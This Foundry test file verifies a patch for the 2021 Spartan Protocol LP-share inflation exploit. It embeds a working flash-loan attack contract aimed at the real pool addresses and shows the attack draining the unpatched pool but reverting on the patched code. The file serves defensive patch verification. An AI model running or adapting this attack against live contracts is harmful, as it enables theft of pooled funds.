// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";

// Patch verification for the Spartan Protocol (May 2021) LP-share inflation.
//
// The fix (patch/fix.diff): Utils.calcLiquidityShare() prices LP units against the
// pool's stored reserves (baseAmount / tokenAmount) instead of the pool's live ERC-20
// balanceOf(), which a bare transfer ("donation") inflates. This is the change Spartan
// shipped in its V1 Utils (spartanswap-contracts V1SP/utilsM.sol). The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/Utils.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. The Pool itself is not changed.
//
// Run: _shared/run_poc.sh 2021-05-Spartan_exp --match-path test/Spartan_patch.sol -vv

interface IPool {
    function swapTo(address token, address member) external payable returns (uint256 outputAmount, uint256 fee);
    function addLiquidity() external returns (uint256 liquidityUnits);
    function removeLiquidity() external returns (uint256 outputBase, uint256 outputToken);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function baseAmount() external view returns (uint256);
    function tokenAmount() external view returns (uint256);
}

interface IToken {
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes memory data) external;
}

IToken constant WBNB = IToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IToken constant SPARTA = IToken(0xE4Ae305ebE1AbE663f261Bc00534067C80ad677C);
IPair constant CAKE_WBNB = IPair(0x0eD7e52944161450477ee417DE9Cd3a859b14fD0);
IPool constant POOL = IPool(0x3de669c4F1f167a8aFBc9993E4753b84b576426f);
address constant UTILS = 0xCaF0366aF95E8A03E269E52DdB3DbB8a00295F91;

/// The DeFiHackLabs attack from test/Spartan_exp.sol (steps 1-8 + repay), moved into its
/// own contract so it can run against both versions.
contract SpartanAttacker {
    function run() external {
        CAKE_WBNB.swap(0, 100_000 ether, address(this), "flashloan 100k WBNB");
    }

    function pancakeCall(address, uint256, uint256 amount1, bytes calldata) external {
        for (uint256 i; i < 4; ++i) {
            WBNB.transfer(address(POOL), 1913.17 ether);
            POOL.swapTo(address(SPARTA), address(this));
        }
        SPARTA.transfer(address(POOL), SPARTA.balanceOf(address(this)));
        WBNB.transfer(address(POOL), 11_853.33 ether);
        POOL.addLiquidity();

        for (uint256 i; i < 9; ++i) {
            WBNB.transfer(address(POOL), 1674.02 ether);
            POOL.swapTo(address(SPARTA), address(this));
        }

        // donate without sync
        SPARTA.transfer(address(POOL), SPARTA.balanceOf(address(this)));
        WBNB.transfer(address(POOL), 21_632.14 ether);

        POOL.transfer(address(POOL), POOL.balanceOf(address(this)));
        POOL.removeLiquidity();

        POOL.addLiquidity();
        POOL.transfer(address(POOL), POOL.balanceOf(address(this)));
        POOL.removeLiquidity();

        uint256 swapAmount = SPARTA.balanceOf(address(this)) / 10;
        for (uint256 i; i < 9; ++i) {
            SPARTA.transfer(address(POOL), swapAmount);
            POOL.swapTo(address(WBNB), address(this));
        }

        WBNB.transfer(address(CAKE_WBNB), amount1 * 1000 / 997);
    }
}

contract SpartanPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcaf0366af95e8a03e269e52ddb3dbb8a00295f91.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_048_832);
        vm.label(address(POOL), "SpartanPool");
        vm.label(UTILS, "Utils");
    }

    function _applyPatch() internal {
        vm.etch(UTILS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original Utils the attack nets ~1,026.71 WBNB out of the pool.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolWbnbBefore = WBNB.balanceOf(address(POOL));
        SpartanAttacker attacker = new SpartanAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB before", poolWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB after", WBNB.balanceOf(address(POOL)), 18);
        assertGt(profit, 1000 ether, "vulnerable pool should be drained");
    }

    /// The same attack against the patched Utils: the redemptions only pay the attacker's
    /// share of the stored reserves, so it cannot repay the flash loan and everything reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWbnbBefore = WBNB.balanceOf(address(POOL));
        uint256 poolSpartaBefore = SPARTA.balanceOf(address(POOL));
        uint256 baseBefore = POOL.baseAmount();
        uint256 tokenBefore = POOL.tokenAmount();
        uint256 supplyBefore = POOL.totalSupply();

        SpartanAttacker attacker = new SpartanAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool WBNB after", WBNB.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("patched: pool SPARTA after", SPARTA.balanceOf(address(POOL)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(WBNB.balanceOf(address(POOL)), poolWbnbBefore, "pool WBNB untouched");
        assertEq(SPARTA.balanceOf(address(POOL)), poolSpartaBefore, "pool SPARTA untouched");
        assertEq(POOL.baseAmount(), baseBefore, "stored SPARTA reserve untouched");
        assertEq(POOL.tokenAmount(), tokenBefore, "stored WBNB reserve untouched");
        assertEq(POOL.totalSupply(), supplyBefore, "LP supply untouched");
    }

    /// Honest LP flow on the patched code: add liquidity, then remove it and get the exact
    /// pro-rata share of the stored reserves. A donation made before the removal is not paid
    /// out to the redeemer.
    function test_patched_removeLiquidityPaysStoredReserveShare() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 200 ether);

        vm.startPrank(alice);
        WBNB.transfer(address(POOL), 100 ether);
        POOL.swapTo(address(SPARTA), alice);
        uint256 spartaIn = SPARTA.balanceOf(alice);
        SPARTA.transfer(address(POOL), spartaIn);
        WBNB.transfer(address(POOL), 100 ether);
        uint256 units = POOL.addLiquidity();
        assertGt(units, 0, "LP units minted");
        assertEq(POOL.balanceOf(alice), units, "alice holds her units");

        vm.stopPrank();

        // Someone donates 5,000 WBNB to the pool without syncing.
        deal(address(WBNB), address(this), 5_000 ether);
        WBNB.transfer(address(POOL), 5_000 ether);

        uint256 expectBase = POOL.baseAmount() * units / POOL.totalSupply();
        uint256 expectToken = POOL.tokenAmount() * units / POOL.totalSupply();

        vm.startPrank(alice);
        POOL.transfer(address(POOL), units);
        (uint256 outBase, uint256 outToken) = POOL.removeLiquidity();
        vm.stopPrank();

        emit log_named_decimal_uint("deposit SPARTA", spartaIn, 18);
        emit log_named_decimal_uint("redeem  SPARTA", outBase, 18);
        emit log_named_decimal_uint("deposit WBNB", 100 ether, 18);
        emit log_named_decimal_uint("redeem  WBNB", outToken, 18);
        assertEq(outBase, expectBase, "SPARTA payout = units * baseAmount / totalSupply");
        assertEq(outToken, expectToken, "WBNB payout = units * tokenAmount / totalSupply");
        assertEq(SPARTA.balanceOf(alice), outBase, "alice received the SPARTA");
        assertEq(WBNB.balanceOf(alice), outToken, "alice received the WBNB");
        assertLt(outToken, 100 ether + 1 ether, "the 5,000 WBNB donation is not paid to the redeemer");
        assertEq(POOL.balanceOf(alice), 0, "units burned");
    }
}
